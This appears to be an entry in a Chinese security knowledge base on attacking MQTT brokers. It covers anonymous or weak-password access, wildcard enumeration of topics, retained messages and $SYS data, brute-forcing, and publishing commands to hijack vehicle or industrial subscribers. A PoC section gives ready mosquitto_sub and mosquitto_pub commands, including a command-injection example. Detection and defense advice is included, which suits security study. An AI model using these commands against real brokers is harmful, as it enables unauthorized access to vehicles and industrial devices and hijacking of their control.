---
id: iot-protocol-mqtt-broker-unauth-weak-cred-topic-injection
title: MQTT Broker 匿名/弱口令接入：通配符枚举主题与保留消息，向命令主题发布指令劫持订阅端
type: scenario
domain: iot
path: iot/protocol
technique: mqtt-broker-unauth-topic-enumeration-command-topic-injection
tags:
- iot
- mqtt
- broker
- unauthorized-access
- weak-password
- topic-enumeration
- command-injection
- vehicle
- ics
- retained-message
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1017
  verified_at: '2026-12-10T01:08:53+08:00'
  notes: 已对照原文核对：nmap 识别 1883、mosquitto 默认未开认证的匿名连接、MQTT-PWN discovery/scans/topics/messages 枚举 $SYS 与业务主题、bruteforce 得到 test:123456、向 commands/serverA 发布 whoami 并在 results/serverA 取得回显，均与原文及截图（10/12/14/25/31/32 已抽核）一致；受害端命令执行脚本为作者自建模拟，真实危害取决于订阅端业务设计，confidence=medium 合理。注意 mosquitto 2.x 起 allow_anonymous 默认 false，卡内“默认安装即 allow_anonymous true”应按原文所用旧版本语境理解。PoC 未在真实环境执行。
url: /docs/iot/protocol/iot-protocol-mqtt-broker-unauth-weak-cred-topic-injection/
draft: false
kb_aliases:
- MQTT Broker 未授权访问
- mosquitto 匿名登录
- MQTT-PWN discovery
- MQTT 主题枚举
- 命令主题注入
- $SYS topic 信息泄露
- MQTT 弱口令爆破
- retained 消息泄露
---

## 一句话结论

车联网/工控场景中的 MQTT Broker 若允许匿名连接或使用弱口令（mosquitto 默认安装即 `allow_anonymous true`），攻击者可绑定/爆破凭据接入 Broker，用通配符订阅 `#` 与 `$SYS/#` 枚举全部主题、保留消息和 Broker 运行信息，再向业务命令主题（如 `commands/xxx`、`iov/vehicles/{VIN}/command/...`）直接 PUBLISH 指令；订阅这些主题并信任 Broker 消息的客户端会执行指令，实现消息窃取与命令通道劫持，在演示环境中直接形成命令执行。

## 原理

- **Broker 端认证默认关闭**：mosquitto 等常见实现默认 `allow_anonymous true`，任何能连到 1883 端口的客户端都可 CONNECT；加固为 `allow_anonymous false` + `password_file` 后，弱口令仍可被字典爆破。
- **订阅通配符无主题限制**：MQTT 的 Topic Filter 支持 `#`（多级）与 `+`（单级）通配；Broker 未配置按用户 ACL 时，一个客户端可订阅全部主题，被动收到所有 PUBLISH 消息。
- **retained 消息长期可读**：发布端设置 retain=true 的消息会保存在 Broker 上，后来的订阅者即使当时无人发布也能立即收到历史消息（如命令回执、状态上报），造成持久信息泄露。
- **$SYS 主题泄露 Broker 信息**：`$SYS/broker/version`、`uptime`、`clients/*`、`load/*`、`messages/*` 等主题暴露 Broker 版本、在线客户端数、消息量等，可用于确认服务与版本。
- **命令通道劫持的根因**：MQTT Broker 是消息路由中心，任何有发布权限的客户端都能向任意主题发布；订阅端只看到"来自 Broker 的消息"，协议不携带发布者身份，无法区分云平台后端与攻击者。于是控制/接入 Broker 即等价于获得向所有命令主题注入指令的能力。
- **危害落地**：演示环境中的订阅端（自建脚本）对 `commands/serverA` 的消息 `subprocess.run(shell=True)` 执行并把结果发布到 `results/serverA`（retain=true）；攻击者发布 `whoami` 即可读到执行结果。真实车联网中对应 T-Box 按 command 主题执行解锁等车控指令、工控边缘设备按主题执行控制动作。

## 触发条件

- Broker 的 1883/8883 端口可达，且保持默认匿名访问，或存在可爆破的弱口令。
- Broker 未按用户/设备配置 topic ACL（默认所有可连接客户端都可发布/订阅任意主题）。
- 业务客户端订阅命令主题并按消息执行敏感动作（车控指令、设备控制、命令执行），且不校验消息签名/来源。
- 演示环境中的命令执行客户端为作者自建模拟（仅说明可达到的效果）；真实危害取决于订阅端业务设计。

## 利用步骤

1. 端口发现与服务识别：`nmap -p 1883 <broker>`，1883/tcp 通常识别为 mqtt。
2. 匿名尝试：`mosquitto_sub -h <broker> -p 1883 -t '#' -v` 或 MQTT-PWN `connect -o <broker> -p 1883`；能收到消息即匿名可读。
3. 收集 Broker 信息：订阅 `$SYS/#`（version/uptime/clients/load/messages），或用 MQTT-PWN `system_info`。
4. 枚举主题与消息：MQTT-PWN `discovery -t 10` 后台订阅通配并记录，`scans`/`topics`/`messages -i <id> -j` 查看主题与消息内容；也可用 `mosquitto_sub -t '#'` 持续监听，注意 retained 消息。
5. 认证加固时先验证匿名失败（`Connection Refused: not authorised`），再用 MQTT-PWN `bruteforce --host <broker>` 或自定义字典爆破口令，得到凭据后 `connect -o <broker> -u <user> -w <pass>`。
6. 命令主题注入：向发现的命令主题 PUBLISH（如 `commands/serverA` 发 `whoami`），并订阅结果主题收执行结果；真实车控场景可对 `iov/vehicles/{VIN}/command/door/lock` 发布解锁指令。

## PoC

```bash
# 1) 匿名订阅全量主题，观察明文业务消息与主题命名
mosquitto_sub -h <broker> -p 1883 -t '#' -v

# 2) Broker 运行信息（版本/在线客户端/负载）
mosquitto_sub -h <broker> -p 1883 -t '$SYS/#' -v

# 3) 弱口令爆破（工具）：mqtt-pwn 内执行
#    bruteforce --host <broker>          # 得到 user:pass
#    connect -o <broker> -u <user> -w <pass>

# 4) 认证后向命令主题发布指令并订阅结果
mosquitto_pub -h <broker> -p 1883 -t 'commands/serverA' -m 'whoami' -u <user> -P <pass>
mosquitto_sub -h <broker> -p 1883 -t 'results/serverA' -v -u <user> -P <pass>
```

MQTT-PWN 的 `discovery -t 10` + `scans -i <id>` + `topics` + `messages -i <id> -j` 可完成主题/消息批量枚举。

## 变体与关联

- 变体：`+`/`#` 组合通配枚举分层主题；retained 消息离线读取；`$SYS` 信息收集；MQTT over WebSocket/TLS 端口同样适用。
- 关联：[[iot-protocol-mqtt-logs-topic-sm4-command-injection]]、[[iot-protocol-mqtt-vin-hash-auth-set-vin-command-injection]]（均为客户端侧主题消息解析漏洞；本卡是 Broker 接入与消息面层面的问题）、[[iot-protocol-rtps-dds-writer-spoofing]]（协议无发布者认证导致指令伪造的同类信任缺陷）、[[rtsp-weakauth-unauth-surveillance-view]]（同类弱口令/未授权服务访问）。
- 边界：若 Broker 配置了按用户/设备的 topic ACL、强制 TLS 客户端证书，或订阅端校验指令签名/时间戳/序号，则命令通道劫持不成立；演示环境的命令执行脚本为作者自建，真实业务未必执行 MQTT 消息中的任意命令。

## 检测与防御

- 防御：`allow_anonymous false` + 强口令或客户端证书；按设备/用户配置最小权限 topic ACL（设备只能订阅自身 command 主题、发布自身 status 主题）；对外只开 TLS（8883）；限制 `$SYS` 对外可见；禁用不必要的通配订阅。
- 防御：业务侧对命令消息做签名、时间戳与序号校验，订阅端拒绝未签名/重放指令；命令与结果主题按 VIN/设备隔离并在云端鉴权。
- 检测：Broker 日志中出现 `#`/`$SYS/#` 等通配订阅、短时间大量 CONNECT 失败（爆破）、非预期 clientid 向命令主题 PUBLISH；车云/工控命令通道出现非平台来源的指令流量。
- 审计：检查 mosquitto 等 Broker 的 `allow_anonymous`、`password_file`、`acl_file` 配置与暴露面；确认命令主题发布权限是否与业务角色绑定。
